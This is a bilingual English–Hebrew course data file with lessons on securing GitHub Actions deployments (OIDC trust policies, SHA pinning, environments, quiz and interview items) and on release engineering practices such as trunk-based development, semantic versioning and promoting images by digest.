<p>This also gives you control. The OIDC token of a job inside a reusable workflow carries a <code>job_workflow_ref</code> claim, which names the workflow file. Add it to the <code>sub</code> claim, and the cloud role can say: "only the platform team's deploy workflow may deploy to prod". An app team can't write its own deploy steps around the guardrails.</p>
<p>The human rules live in <strong>environments</strong> (<code>environment: production</code>): up to 6 required reviewers, people or teams, with "prevent self-review"; a wait timer; the branches and tags that may deploy (only <code>main</code>, or <code>v*</code> tags); and secrets that a job receives only after the gates pass. On private repos, required reviewers need GitHub Enterprise. Together with a trust policy on <code>environment:production</code>, a workflow on a random branch can't even get prod credentials.</p>
<blockquote>⚠️ Production tip: a human approval on every prod deploy feels safe, but at 20 deploys/day it becomes a rubber stamp. Prefer automatic gates (tests, canary analysis, SLO burn), and keep people for infra changes, the first deploy of a service, or freeze periods.</blockquote>
<p>Compare this with the ten-minute version from the opening. There is no stored key, the actions are pinned, each job gets only its own permissions, and the environment decides who can reach prod. Remember one thing: a workflow is code that holds your cloud. To continue, read <a href="#/lesson/release-engineering">Release Engineering</a>, about what the pipeline should ship, and <a href="#/lesson/staff-supply-chain">Software Supply Chain</a>.</p>`,
        he: `<p>אם לכל אחד מ-200 ה-repos יש עותק משלו של ה-YAML, העותקים מתרחקים זה מזה תוך חודשים. <strong>Reusable workflow</strong> הוא pipeline מרכזי אחד עם גרסאות, ש-repos קוראים לו כמו לפונקציה. הנה הפונקציה, עם שני inputs:</p>
<pre># acme/platform-workflows/.github/workflows/deploy.yml
on:
  workflow_call:
    inputs:
      service: { type: string, required: true }
      environment: { type: string, required: true }
jobs:
  deploy:
    runs-on: ubuntu-24.04
    environment: \${{ inputs.environment }}
    permissions: { contents: read, id-token: write }
    steps:
      - run: echo "deploying \${{ inputs.service }}"</pre>
<p>והנה הקריאה מה-repo של מוצר. היא נעולה לפי SHA, כמו כל action אחר:</p>
<pre># caller in acme/api
jobs:
  prod:
    uses: acme/platform-workflows/.github/workflows/deploy.yml@&lt;sha&gt;
    with: { service: api, environment: production }
    secrets: inherit</pre>
<p>זה נותן גם שליטה. ב-OIDC token של job בתוך reusable workflow יש claim בשם <code>job_workflow_ref</code>, שאומר מהו קובץ ה-workflow. הוסף אותו ל-claim שנקרא <code>sub</code>, וה-role בענן יכול להגיד: "רק ה-workflow של צוות ה-platform רשאי לעשות deploy לפרוד". צוות אפליקציה לא יכול לכתוב steps משלו שעוקפים את ה-guardrails.</p>
<p>הכללים האנושיים נמצאים ב-<strong>environments</strong> (השורה <code>environment: production</code>): עד 6 required reviewers, אנשים או צוותים, עם "prevent self-review"; טיימר המתנה; ה-branches וה-tags שמותר להם לעשות deploy (רק <code>main</code>, או tags של <code>v*</code>); ו-secrets ש-job מקבל רק אחרי שכל ה-gates עברו. ב-repos פרטיים, required reviewers דורשים GitHub Enterprise. יחד עם trust policy על <code>environment:production</code>, workflow מ-branch אקראי לא יכול אפילו להשיג credentials לפרוד.</p>
<blockquote>⚠️ טיפ לפרודקשן: אישור אנושי על כל deploy לפרוד מרגיש בטוח, אבל ב-20 deploys ביום הוא הופך לחותמת גומי. עדיף gates אוטומטיים (טסטים, canary analysis, SLO burn), ולהשאיר אנשים לשינויי תשתית, ל-deploy ראשון של שירות או לתקופות freeze.</blockquote>
<p>השווה את זה לגרסה של עשר הדקות מהפתיחה. אין מפתח שמור, ה-actions נעולים, כל job מקבל רק את ההרשאות שלו, וה-environment קובע מי מגיע לפרוד. זכור דבר אחד: workflow הוא קוד שמחזיק את הענן שלך. להמשך, קרא על <a href="#/lesson/release-engineering">Release Engineering</a>, על מה שה-pipeline אמור לשחרר, ועל <a href="#/lesson/staff-supply-chain">Software Supply Chain</a>.</p>`
      }
    }
  ],
  diagram: "PR (fork) --pull_request--> runner [no secrets, read-only token]\nmerge -> main --push--> build+test --> image@sha256 --> deploy job\n                                                     environment: production (reviewers, branch rule)\n                                                     | id-token: write\n                                                     v\n            token.actions.githubusercontent.com --JWT sub=repo:acme/api:environment:production--> AWS STS\n                                                     <-- 15-60 min credentials --",
  handsOn: [
    { cmd: "gh api repos/acme/api/actions/permissions/workflow", what: { en: "Check the repo's default GITHUB_TOKEN permission (read vs write) and whether Actions may approve PRs.", he: "לבדוק מה הרשאת ברירת המחדל של GITHUB_TOKEN ב-repo (read או write) והאם Actions יכול לאשר PR-ים." } },
    { cmd: "grep -rnE 'uses: [^@]+@(v[0-9]|main|master)' .github/workflows/", what: { en: "Find actions pinned to a mutable tag or branch instead of a commit SHA.", he: "למצוא actions שנעולים על tag או branch שניתנים לשינוי במקום על commit SHA." } },
    { cmd: "pipx run zizmor .github/workflows/", what: { en: "Static-analyze workflows for pwn requests, template injection, unpinned actions and excessive permissions.", he: "ניתוח סטטי של ה-workflows: pwn requests, template injection, actions לא נעולים והרשאות מופרזות." } },
    { cmd: "aws iam get-role --role-name gha-api-deploy --query 'Role.AssumeRolePolicyDocument'", what: { en: "Read the OIDC trust policy and verify the sub condition pins one repo and environment, not a wildcard.", he: "לקרוא את ה-trust policy של OIDC ולוודא שה-condition על sub נועל repo וסביבה אחד, לא wildcard." } },
    { cmd: "gh run list --workflow deploy.yml --limit 20 --json conclusion,event,headBranch,createdAt", what: { en: "Audit recent deploy runs: which events and branches actually triggered them.", he: "לבדוק את ריצות ה-deploy האחרונות: אילו events ו-branches באמת הפעילו אותן." } }
  ],
  mnemonic: {
    en: "OPPE: OIDC not keys, Permissions minimal, Pin by SHA, Ephemeral runners — and fork code never meets secrets.",
    he: "OPPE: OIDC ולא מפתחות, Permissions מינימליות, Pin לפי SHA, runners מסוג Ephemeral — וקוד מ-fork אף פעם לא פוגש secrets."
  },
  pitfalls: [
    { en: "Using pull_request_target to 'make secrets work for fork PRs' and then checking out the PR head. That is remote code execution with your secrets by design.", he: "להשתמש ב-pull_request_target כדי 'שה-secrets יעבדו ל-PR-ים מ-fork' ואז לעשות checkout ל-head של ה-PR. זה remote code execution עם ה-secrets שלך, by design." },
    { en: "OIDC trust policy with StringLike on repo:org/* or missing the sub condition entirely: any workflow in the org (or, without aud/sub checks, potentially anyone's GitHub workflow) can assume the role.", he: "Trust policy של OIDC עם StringLike על repo:org/* או בלי condition על sub בכלל: כל workflow בארגון (ובלי בדיקות aud/sub אולי כל workflow ב-GitHub) יכול לקבל את ה-role." },
    { en: "Persistent self-hosted runners shared between PR builds and prod deploys — one malicious build leaves a process behind that reads the next job's secrets.", he: "Self-hosted runners קבועים שמשותפים בין builds של PR ל-deploys לפרוד — build זדוני אחד משאיר תהליך שקורא את ה-secrets של ה-job הבא." },
    { en: "Leaving the 360-minute default timeout: a hung integration test on a 64-core larger runner quietly costs more than the team's coffee budget.", he: "להשאיר את ה-timeout ברירת המחדל של 360 דקות: טסט integration תקוע על larger runner של 64 cores עולה בשקט יותר מתקציב הקפה של הצוות." }
  ],
  interview: [
    {
      q: { en: "How do you let GitHub Actions deploy to AWS without storing any AWS keys?", he: "איך נותנים ל-GitHub Actions לעשות deploy ל-AWS בלי לשמור שום מפתח של AWS?" },
      a: { en: "Register token.actions.githubusercontent.com as an IAM OIDC provider, create a role whose trust policy allows sts:AssumeRoleWithWebIdentity only when aud is sts.amazonaws.com and sub equals repo:org/repo:environment:production (in repos created after July 15, 2026, sub also carries the numeric owner and repo IDs). The job requests id-token: write, gets a signed JWT, exchanges it for 15-60 minute credentials. Nothing static exists to leak; scope the role's permissions to the deploy and use a separate read-only role for PRs.", he: "רושמים את token.actions.githubusercontent.com כ-OIDC provider ב-IAM, יוצרים role שה-trust policy שלו מתיר sts:AssumeRoleWithWebIdentity רק כש-aud הוא sts.amazonaws.com ו-sub שווה ל-repo:org/repo:environment:production (ב-repos שנוצרו אחרי 15 ביולי 2026, sub כולל גם את המזהים המספריים של הבעלים ושל ה-repo). ה-job מבקש id-token: write, מקבל JWT חתום ומחליף אותו ב-credentials ל-15-60 דקות. אין שום דבר סטטי שיכול לדלוף; מגבילים את ההרשאות של ה-role ל-deploy בלבד ונותנים role נפרד ו-read-only ל-PR-ים." }
    },
    {
      q: { en: "Why pin actions by SHA if you trust the vendor?", he: "למה לנעול actions לפי SHA אם אתה סומך על הספק?" },
      a: { en: "You trust the vendor's intent, not the security of their account. Tags and branches are mutable pointers; whoever compromises the maintainer's token can move v4 to malicious code and you pull it on the next run — exactly what happened with tj-actions/changed-files in 2025. A full 40-char SHA is content-addressed and immutable. Updates come via Dependabot PRs you review.", he: "אתה סומך על הכוונות של הספק, לא על האבטחה של החשבון שלו. Tags ו-branches הם מצביעים שניתנים לשינוי; מי שפורץ ל-token של ה-maintainer יכול להזיז את v4 לקוד זדוני ואתה מושך אותו בריצה הבאה — בדיוק מה שקרה עם tj-actions/changed-files ב-2025. SHA מלא של 40 תווים הוא content-addressed ולא ניתן לשינוי. עדכונים מגיעים דרך PR-ים של Dependabot שאתה עובר עליהם." }
    }
  ],
  quiz: [
    {
      q: { en: "A fork PR triggers a workflow on pull_request (not _target). What does the job get?", he: "PR מ-fork מפעיל workflow על pull_request (לא _target). מה ה-job מקבל?" },
      options: [
        { en: "All repo secrets and a write token", he: "את כל ה-secrets של ה-repo ו-token עם הרשאות כתיבה" },
        { en: "No secrets and a read-only GITHUB_TOKEN", he: "בלי secrets ו-GITHUB_TOKEN שהוא read-only" },
        { en: "Secrets, but only environment secrets", he: "Secrets, אבל רק של environments" },
        { en: "Nothing — fork PRs never run workflows", he: "כלום — PR-ים מ-fork אף פעם לא מריצים workflows" }
      ],
      answer: 1,
      explain: { en: "Fork PRs run the untrusted PR code, so GitHub withholds secrets and downgrades the token to read-only. pull_request_target is the variant that runs the default branch's workflow with secrets.", he: "PR-ים מ-fork מריצים קוד לא אמין, אז GitHub לא מעביר secrets ומוריד את ה-token ל-read-only. pull_request_target הוא הווריאנט שמריץ את ה-workflow מ-branch ברירת המחדל עם secrets." }
    },
    {
      q: { en: "Which OIDC trust condition is safest for a prod deploy role?", he: "איזה condition ב-trust של OIDC הכי בטוח ל-role של deploy לפרוד?" },
      options: [
        { en: "StringLike sub: repo:acme/*", he: "StringLike על sub: repo:acme/*" },
        { en: "Only aud = sts.amazonaws.com", he: "רק aud = sts.amazonaws.com" },
        { en: "StringEquals sub: repo:acme/api:environment:production plus aud check", he: "StringEquals על sub: repo:acme/api:environment:production יחד עם בדיקת aud" },
        { en: "StringEquals sub: repo:acme/api:pull_request", he: "StringEquals על sub: repo:acme/api:pull_request" }
      ],
      answer: 2,
      explain: { en: "Pin one repo and the protected environment, so only jobs that passed the environment's reviewers and branch rules get prod credentials. Wildcards or aud-only checks let other repos (or any workflow) assume it.", he: "נועלים repo אחד והסביבה המוגנת, כך שרק jobs שעברו את ה-reviewers וכללי ה-branch של הסביבה מקבלים credentials לפרוד. Wildcard או בדיקה של aud בלבד מאפשרים ל-repos אחרים (או לכל workflow) לקבל אותו." }
    },
    {
      q: { en: "What does concurrency: { group: deploy-production, cancel-in-progress: false } do when three deploys are triggered quickly?", he: "מה עושה concurrency: { group: deploy-production, cancel-in-progress: false } כששלושה deploys מופעלים מהר אחד אחרי השני?" },
      options: [
        { en: "Runs all three in parallel", he: "מריץ את שלושתם במקביל" },
        { en: "Cancels the running deploy and starts the newest", he: "מבטל את ה-deploy שרץ ומתחיל את החדש ביותר" },
        { en: "The first runs; the second is pending until the third replaces it; then the third runs", he: "הראשון רץ; השני ממתין עד שהשלישי מחליף אותו; ואז השלישי רץ" },
        { en: "Fails the second and third runs", he: "מכשיל את הריצה השנייה והשלישית" }
      ],
      answer: 2,
      explain: { en: "By default a concurrency group allows one running and one pending run (queue: max lets more of them wait). A newer pending run replaces the older pending one; with cancel-in-progress false the running deploy is never interrupted.", he: "כברירת מחדל, concurrency group מאפשר ריצה אחת שרצה ואחת שממתינה (עם queue: max יותר ריצות יכולות לחכות). ריצה ממתינה חדשה מחליפה את הממתינה הישנה; עם cancel-in-progress false ה-deploy שרץ אף פעם לא נקטע." }
    },
    {
      q: { en: "Why are persistent self-hosted runners dangerous even on a private repo?", he: "למה self-hosted runners קבועים מסוכנים גם ב-repo פרטי?" },
      options: [
        { en: "They are slower than hosted runners", he: "הם איטיים יותר מ-runners מסוג hosted" },
        { en: "A job can leave files or processes behind that tamper with or read later jobs, including prod deploys", he: "Job יכול להשאיר קבצים או תהליכים שמשבשים או קוראים jobs מאוחרים יותר, כולל deploys לפרוד" },
        { en: "GitHub bills them double", he: "GitHub מחייב עליהם כפול" },
        { en: "They cannot use OIDC", he: "הם לא יכולים להשתמש ב-OIDC" }
      ],
      answer: 1,
      explain: { en: "State survives between jobs: poisoned caches, modified tool binaries, background processes. Ephemeral runners (one job then destroy, e.g. ARC) remove the cross-job channel.", he: "State שורד בין jobs: caches מורעלים, בינארים של כלים ששונו, תהליכים ברקע. Runners מסוג ephemeral (job אחד ואז השמדה, למשל עם ARC) מבטלים את הערוץ בין jobs." }
    }
  ],
  related: ["cloud-cicd", "staff-supply-chain", "cloud-secrets-management", "cloud-iam-security", "staff-zero-trust-secrets"]
});

/* ------------------------------------------------------------------ 2. Release engineering */
window.INFRA.lessons.push({
  id: "release-engineering",
  track: "cloud",
  order: 61,
  icon: "🏷️",
  level: 2,
  minutes: 15,
  title: { en: "Release Engineering", he: "Release Engineering – איך משחררים גרסאות" },
  tldr: {
    en: "Integrate on trunk, version with semver derived from conventional commits, build one immutable artifact and promote it by digest through environments, and decide per change whether to roll back or roll forward — the release process should be boring and reversible.",
    he: "עושים integration על trunk, נותנים גרסאות לפי semver שנגזרות מ-conventional commits, בונים artifact אחד immutable ומקדמים אותו לפי digest בין הסביבות, ומחליטים לכל שינוי אם עושים rollback או roll-forward — תהליך השחרור צריך להיות משעמם והפיך."
  },
  intro: {
    en: `<p>It's release day. Forty changes have been waiting for a month, two of them conflict, and nobody is sure whether the image that passed staging is the one going to production. If something breaks, "roll back" is a word in the document, and not something anyone has tried.</p>
<p>Teams that release many times a day aren't braver. They made each release small, boring and reversible. By the end of this lesson you'll be able to do the same: choose a branching model, number versions automatically, ship the exact bytes that were tested, and know in advance how to go back.</p>`,
    he: `<p>יום release. ארבעים שינויים מחכים כבר חודש, שניים מהם מתנגשים, ואף אחד לא בטוח שה-image שעבר את staging הוא זה שעולה לפרוד. אם משהו יישבר, "rollback" הוא מילה במסמך, ולא משהו שמישהו ניסה.</p>
<p>צוותים שמשחררים הרבה פעמים ביום לא אמיצים יותר. הם הפכו כל שחרור לקטן, משעמם והפיך. בסוף השיעור תדע לעשות את זה גם אתה: לבחור מודל branches, למספר גרסאות אוטומטית, לשחרר בדיוק את הבייטים שנבדקו, ולדעת מראש איך חוזרים אחורה.</p>`
  },
  analogy: {
    en: "Think of a train station. Continuous deployment is a tram that leaves whenever a passenger boards; a release train leaves every two weeks at 09:00 sharp — if your change misses it, it takes the next one, the train never waits. Build once, promote many is putting the passenger in one sealed carriage: the same carriage rolls through every station, you only change the destination sign.",
    he: "תחשוב על תחנת רכבת. Continuous deployment זה רכבת קלה שיוצאת בכל פעם שעולה נוסע; release train יוצאת כל שבועיים ב-09:00 בדיוק — אם השינוי שלך פספס אותה, הוא עולה על הבאה, הרכבת לא מחכה. Build once, promote many זה לשים את הנוסע בקרון אחד אטום: אותו קרון עובר בכל התחנות, ומחליפים רק את שלט היעד."
  },
  sections: [
    {
      h: { en: "Branching: where the forty changes wait", he: "Branching: איפה מחכים ארבעים השינויים" },
      body: {
        en: `<p>Changes pile up on branches, so we start there. <strong>GitFlow</strong> (2010) keeps two permanent branches, <code>develop</code> and <code>main</code>, and adds <code>feature/*</code>, <code>release/*</code> and <code>hotfix/*</code>. It suits software that ships as separate versions you support in parallel, like an on-prem product with v3 and v4 at customers.</p>
<p>For a SaaS that deploys daily it's only overhead. Features sit on branches for weeks, merges are big and painful, and finding out what runs in prod takes detective work. In 2020 its own author added a note that recommends simpler flows for software that is delivered continuously.</p>
<p>In <strong>trunk-based development</strong> everyone merges small changes into <code>main</code> at least daily, and a branch lives for hours. Unfinished work is merged too, but hidden behind a <strong>feature flag</strong>, a switch in the code. DORA's research consistently links this way of working (≤3 active branches, merging at least daily, no code freezes) with better delivery performance. Compare the two by how long a change waits:</p>
<table>
<tr><th></th><th>Trunk-based</th><th>GitFlow</th></tr>
<tr><td>Branch lifetime</td><td>hours to 1-2 days</td><td>days to weeks</td></tr>
<tr><td>Release unit</td><td>any green commit on main</td><td><code>release/x.y</code> branch</td></tr>
<tr><td>Incomplete features</td><td>feature flags</td><td>long feature branches</td></tr>
<tr><td>Fits</td><td>SaaS, services, continuous delivery</td><td>versioned products with parallel support</td></tr>
</table>
<p>There is a useful middle ground for products: trunk-based development <em>plus</em> short release branches cut from main (<code>release/2.3</code>), which receive only cherry-picked fixes.</p>
<blockquote>💡 Real world: with many developers, trunk-based needs a <strong>merge queue</strong> (GitHub merge queue, Mergify). It tests each PR against the latest main plus the PRs ahead of it, so two green PRs can't combine into a red main.</blockquote>
<p>When main moves all day, which commit is "version 2.4"?</p>`,
        he: `<p>שינויים נערמים על branches, אז נתחיל שם. <strong>GitFlow</strong> (2010) מחזיק שני branches קבועים, <code>develop</code> ו-<code>main</code>, ומוסיף <code>feature/*</code>, <code>release/*</code> ו-<code>hotfix/*</code>. הוא מתאים לתוכנה שמשוחררת בגרסאות נפרדות שתומכים בהן במקביל, כמו מוצר on-prem עם v3 ו-v4 אצל לקוחות.</p>
<p>ל-SaaS שעושה deploy כל יום זה רק overhead. features יושבים שבועות על branches, ה-merges גדולים וכואבים, וכדי להבין מה רץ בפרוד צריך עבודת בילוש. ב-2020 הכותב המקורי בעצמו הוסיף הערה שממליצה על flows פשוטים יותר לתוכנה שמשוחררת ברציפות.</p>
<p>ב-<strong>trunk-based development</strong> כולם עושים merge לשינויים קטנים ל-<code>main</code> לפחות פעם ביום, ו-branch חי שעות. גם עבודה לא גמורה נכנסת, אבל מוסתרת מאחורי <strong>feature flag</strong>, מתג בתוך הקוד. המחקר של DORA מקשר שוב ושוב את דרך העבודה הזאת (עד 3 branches פעילים, merge לפחות פעם ביום, בלי code freezes) עם ביצועי delivery טובים יותר. השווה בין השניים לפי כמה זמן שינוי מחכה:</p>
<table>
<tr><th></th><th>Trunk-based</th><th>GitFlow</th></tr>
<tr><td>אורך חיים של branch</td><td>שעות עד יום-יומיים</td><td>ימים עד שבועות</td></tr>
<tr><td>יחידת שחרור</td><td>כל commit ירוק על main</td><td>branch של <code>release/x.y</code></td></tr>
<tr><td>Features לא גמורים</td><td>feature flags</td><td>feature branches ארוכים</td></tr>
<tr><td>מתאים ל</td><td>SaaS, שירותים, continuous delivery</td><td>מוצרים עם גרסאות ותמיכה מקבילה</td></tr>
</table>
<p>יש דרך ביניים שימושית למוצרים: trunk-based development <em>ועוד</em> release branches קצרים שנחתכים מ-main (למשל <code>release/2.3</code>) ומקבלים רק תיקונים ב-cherry-pick.</p>
<blockquote>💡 מהשטח: עם הרבה מפתחים, trunk-based צריך <strong>merge queue</strong> (למשל GitHub merge queue או Mergify). הוא בודק כל PR מול ה-main העדכני ועוד ה-PR-ים שלפניו בתור, ולכן שני PR-ים ירוקים לא יכולים להתחבר ל-main אדום.</blockquote>
<p>כש-main זז כל היום, איזה commit הוא "גרסה 2.4"?</p>`
      }
    },
    {
      h: { en: "Version numbers that write themselves", he: "מספרי גרסה שנכתבים לבד" },
      body: {
        en: `<p>A version number is a promise to whoever depends on you. In <strong>Semantic Versioning</strong>, <code>MAJOR.MINOR.PATCH</code>, a MAJOR change breaks something, a MINOR adds a compatible feature, and a PATCH is a compatible fix. A pre-release sorts before the release (<code>2.0.0-rc.1 &lt; 2.0.0</code>). Anything in <code>0.y.z</code> may break at any time, so users of a <code>0.x</code> library pin an exact version.</p>
<p>If every commit says which kind of change it is, a tool can compute the number. That's what <strong>Conventional Commits</strong> are for. Look at the start of each line, and at the one with <code>!</code>:</p>
<pre>fix(api): return 404 instead of 500 for unknown order      -&gt; PATCH
feat(api): add ?status filter to GET /orders                -&gt; MINOR
feat(api)!: remove deprecated /v1/orders endpoint           -&gt; MAJOR

BREAKING CHANGE: clients must migrate to /v2/orders         (footer also -&gt; MAJOR)</pre>
<p>The word before the colon chooses the bump. The <code>!</code>, or a <code>BREAKING CHANGE</code> footer, makes it a MAJOR whatever the word is.</p>
<p>Several tools turn this into tags and changelogs. <strong>release-please</strong> keeps one open "Release PR" that collects the changes, and merging it creates the tag and the GitHub release. <strong>semantic-release</strong> does everything automatically on every merge. <strong>Changesets</strong> suits JS monorepos with many packages, and <strong>git-cliff</strong> writes only the changelog. If you squash-merge, check the format of the PR title with commitlint.</p>
<blockquote>⚠️ Production tip: a changelog is for people, not a dump of <code>git log</code>. Group it by Features / Fixes / Breaking, link the PRs, and write the breaking part as a migration guide. Generated is fine, unedited noise isn't.</blockquote>
<p>Now the commit has a number. How do we make sure that what was tested is what runs?</p>`,
        he: `<p>מספר גרסה הוא הבטחה למי שתלוי בך. ב-<strong>Semantic Versioning</strong>, כלומר <code>MAJOR.MINOR.PATCH</code>, שינוי MAJOR שובר משהו, MINOR מוסיף feature תואם לאחור, ו-PATCH הוא תיקון תואם לאחור. גרסת pre-release ממוינת לפני הגרסה עצמה (<code>2.0.0-rc.1 &lt; 2.0.0</code>). כל דבר ב-<code>0.y.z</code> יכול להישבר בכל רגע, ולכן מי שמשתמש בספרייה בגרסה <code>0.x</code> נועל גרסה מדויקת.</p>
<p>אם כל commit אומר איזה סוג של שינוי הוא, כלי יכול לחשב את המספר. בשביל זה קיימים <strong>Conventional Commits</strong>. הסתכל על תחילת כל שורה, ועל השורה עם <code>!</code>:</p>
<pre>fix(api): return 404 instead of 500 for unknown order      -&gt; PATCH
feat(api): add ?status filter to GET /orders                -&gt; MINOR
feat(api)!: remove deprecated /v1/orders endpoint           -&gt; MAJOR

BREAKING CHANGE: clients must migrate to /v2/orders         (footer also -&gt; MAJOR)</pre>
<p>המילה שלפני הנקודתיים קובעת איזה מספר עולה. הסימן <code>!</code>, או footer של <code>BREAKING CHANGE</code>, הופך את השינוי ל-MAJOR בלי קשר למילה.</p>
<p>כמה כלים הופכים את זה ל-tags ול-changelogs. <strong>release-please</strong> מחזיק "Release PR" פתוח אחד שאוסף את השינויים, ו-merge שלו יוצר את ה-tag ואת ה-GitHub release. <strong>semantic-release</strong> עושה הכול אוטומטית בכל merge. <strong>Changesets</strong> מתאים ל-monorepos של JS עם הרבה packages, ו-<strong>git-cliff</strong> כותב רק את ה-changelog. אם עושים squash-merge, בודקים את הפורמט של כותרת ה-PR עם commitlint.</p>
<blockquote>⚠️ טיפ לפרודקשן: changelog נכתב לבני אדם, הוא לא dump של <code>git log</code>. קבץ אותו לפי Features, אחר כך Fixes ואחר כך Breaking, קשר ל-PR-ים, וכתוב את החלק השובר כמדריך מיגרציה. לייצר אותו אוטומטית זה בסדר, רעש שאף אחד לא ערך זה לא.</blockquote>
<p>עכשיו ל-commit יש מספר. איך מוודאים שמה שנבדק הוא מה שרץ?</p>`
      }
    },
    {
      h: { en: "Build once, promote many", he: "בונים פעם אחת, מקדמים הרבה" },
      body: {
        en: `<p>Many pipelines build the image again for each environment. It's the same commit, so it feels safe. But in between, the base image was updated or a dependency moved, and staging tested different bytes than the ones prod runs.</p>
<p>So build <strong>once</strong>, sign the result, and promote the <em>same digest</em>. A digest is the hash of the image's content, so it can't point to anything else. In this script, look at what happens after the first block: is anything built again?</p>
<pre># CI on main: build, push, sign, record the digest
docker buildx build --push -t ghcr.io/acme/api:sha-3f2a9c1 .
DIGEST=$(crane digest ghcr.io/acme/api:sha-3f2a9c1)     # sha256:9b1e...
cosign sign --yes ghcr.io/acme/api@$DIGEST

# promote = a pointer move, not a rebuild
crane tag ghcr.io/acme/api@$DIGEST staging
# ...after staging tests + soak:
crane copy ghcr.io/acme/api@$DIGEST registry.prod.acme.io/api@$DIGEST   # separate prod registry
</pre>
<p>No. Promotion only moves a pointer (<code>crane tag</code>) or copies the same image to another registry (<code>crane copy</code>). In GitOps it's even smaller, a PR that changes one line:</p>
<pre># envs/prod/kustomization.yaml
images:
  - name: ghcr.io/acme/api
    digest: sha256:9b1e4c...        # same digest staging ran for 24h</pre>
<p>Configuration does differ between environments: replica counts, URLs, references to secrets. The artifact doesn't. Kargo, Argo CD Image Updater or a simple "promote" workflow can open that PR for you. Admission policies (Kyverno, Sigstore policy-controller) can also require that a prod digest carries a signature, and an attestation, a signed statement, that it passed staging's tests.</p>
<blockquote>💡 Real world: tag images with the git SHA for people (<code>sha-3f2a9c1</code>), but deploy by digest. Anyone with push rights can move a tag. A digest is the content itself.</blockquote>
<p>We can release at any moment. Should we?</p>`,
        he: `<p>הרבה pipelines בונים את ה-image מחדש לכל סביבה. זה אותו commit, אז זה מרגיש בטוח. אבל בינתיים ה-base image התעדכן או ש-dependency זז, ו-staging בדק בייטים אחרים ממה שרץ בפרוד.</p>
<p>לכן בונים <strong>פעם אחת</strong>, חותמים על התוצאה, ומקדמים את <em>אותו digest</em>. ה-digest הוא ה-hash של תוכן ה-image, ולכן הוא לא יכול להצביע על משהו אחר. בסקריפט, הסתכל מה קורה אחרי הבלוק הראשון: האם משהו נבנה שוב?</p>
<pre># CI on main: build, push, sign, record the digest
docker buildx build --push -t ghcr.io/acme/api:sha-3f2a9c1 .
DIGEST=$(crane digest ghcr.io/acme/api:sha-3f2a9c1)     # sha256:9b1e...
cosign sign --yes ghcr.io/acme/api@$DIGEST

# promote = a pointer move, not a rebuild
crane tag ghcr.io/acme/api@$DIGEST staging
# ...after staging tests + soak:
crane copy ghcr.io/acme/api@$DIGEST registry.prod.acme.io/api@$DIGEST   # separate prod registry
</pre>
<p>לא. קידום רק מזיז מצביע (<code>crane tag</code>) או מעתיק את אותו image ל-registry אחר (<code>crane copy</code>). ב-GitOps זה קטן עוד יותר, PR שמשנה שורה אחת:</p>
<pre># envs/prod/kustomization.yaml
images:
  - name: ghcr.io/acme/api
    digest: sha256:9b1e4c...        # same digest staging ran for 24h</pre>
<p>ה-config כן שונה בין סביבות: מספר replicas, כתובות, הפניות ל-secrets. ה-artifact לא. Kargo, או Argo CD Image Updater, או workflow פשוט של "promote" יכולים לפתוח את ה-PR הזה בשבילך. admission policies (כמו Kyverno או Sigstore policy-controller) יכולים גם לחייב שה-digest בפרוד נושא חתימה, ו-attestation, הצהרה חתומה, שהוא עבר את הטסטים של staging.</p>
<blockquote>💡 מהשטח: תייג images לפי git SHA בשביל בני אדם (<code>sha-3f2a9c1</code>), אבל עשה deploy לפי digest. את ה-tag יכול להזיז כל מי שיש לו הרשאת push. ה-digest הוא התוכן עצמו.</blockquote>
<p>אנחנו יכולים לשחרר בכל רגע. האם כדאי?</p>`
      }
    },
    {
      h: { en: "How often to release, and who has to keep up", he: "כמה לשחרר, ומי צריך לעמוד בקצב" },
      body: {
        en: `<p>It depends on who installs the release. For a service you fully control, <strong>continuous deployment</strong> fits: every merge that passes the gates reaches prod, typically within an hour. When each release has a cost of its own (app store review, a customer upgrade, an on-prem install, a regulator's signature), use a <strong>release train</strong>. It leaves on a fixed schedule: weekly, biweekly, or like Chrome, every 4 weeks from 2021 and every two weeks since September 2026. What is merged and ready by the cut-off gets on, and nothing waits for a late feature.</p>
<p><strong>The API of a service</strong> moves at another pace. You may deploy 50 times a day, but the contract stays stable. An optional field or a new endpoint needs no new version. A breaking change goes through <strong>expand → migrate → contract</strong>: add v2, run both, measure the v1 traffic of each client, announce with the <code>Deprecation</code> and <code>Sunset</code> headers, and remove v1 when its traffic reaches zero or the date passes. Kubernetes is even stricter: an API version that is GA may be deprecated, but isn't removed within the same major version.</p>
<p><strong>Libraries</strong> run inside other people's code. Deprecate in a MINOR, with a warning and a replacement, remove only in the next MAJOR, and publish a migration guide. Breaking a library is cheap for you and expensive for each user. Hyrum's law says that somebody depends on every behavior they can observe, documented or not.</p>
<p>With <strong>mobile and desktop</strong>, rollback doesn't exist. Once v5.2 is on a phone, you can't take it back. So you release slowly and prepare switches:</p>
<ul>
<li><strong>Staged rollouts:</strong> by percentage in Google Play. The App Store has a phased release over 7 days (1%, 2%, 5%, 10%, 20%, 50%, 100%) that you can pause.</li>
<li><strong>Control from the server:</strong> kill switches, remote config, and a minimum supported version that forces an upgrade.</li>
<li><strong>Patient APIs:</strong> they tolerate clients several versions old, for months.</li>
<li><strong>On desktop, also:</strong> code signing, macOS notarization, and auto-update channels (stable/beta) with frameworks like Sparkle or Squirrel.</li>
</ul>
<p>On the server we do have a way back. When do we use it?</p>`,
        he: `<p>תלוי מי מתקין את הגרסה. לשירות שבשליטה מלאה שלך מתאים <strong>continuous deployment</strong>: כל merge שעובר את ה-gates מגיע לפרוד, בדרך כלל תוך שעה. כשלכל שחרור יש מחיר משלו (בדיקה של app store, שדרוג אצל לקוח, התקנת on-prem, חתימה של רגולטור), משתמשים ב-<strong>release train</strong>. הרכבת יוצאת בלוח זמנים קבוע: כל שבוע, כל שבועיים, או כמו Chrome, כל 4 שבועות מאז 2021 וכל שבועיים מאז ספטמבר 2026. מה שעבר merge ומוכן עד ה-cut-off עולה, וכלום לא מחכה ל-feature שמאחר.</p>
<p><strong>ה-API של שירות</strong> זז בקצב אחר. אתה יכול לעשות deploy 50 פעם ביום, אבל החוזה נשאר יציב. שדה אופציונלי או endpoint חדש לא צריכים גרסה חדשה. שינוי שובר עובר <strong>הרחבה ← מעבר ← צמצום</strong> (expand, migrate, contract): מוסיפים v2, מריצים את שתיהן, מודדים את התעבורה ל-v1 לפי client, מודיעים עם ה-headers של <code>Deprecation</code> ו-<code>Sunset</code>, ומסירים את v1 כשהתעבורה אליה מגיעה לאפס או כשהתאריך עובר. ב-Kubernetes מחמירים עוד יותר: גרסת API שהיא GA יכולה להיות deprecated, אבל לא מוסרת באותה גרסת major.</p>
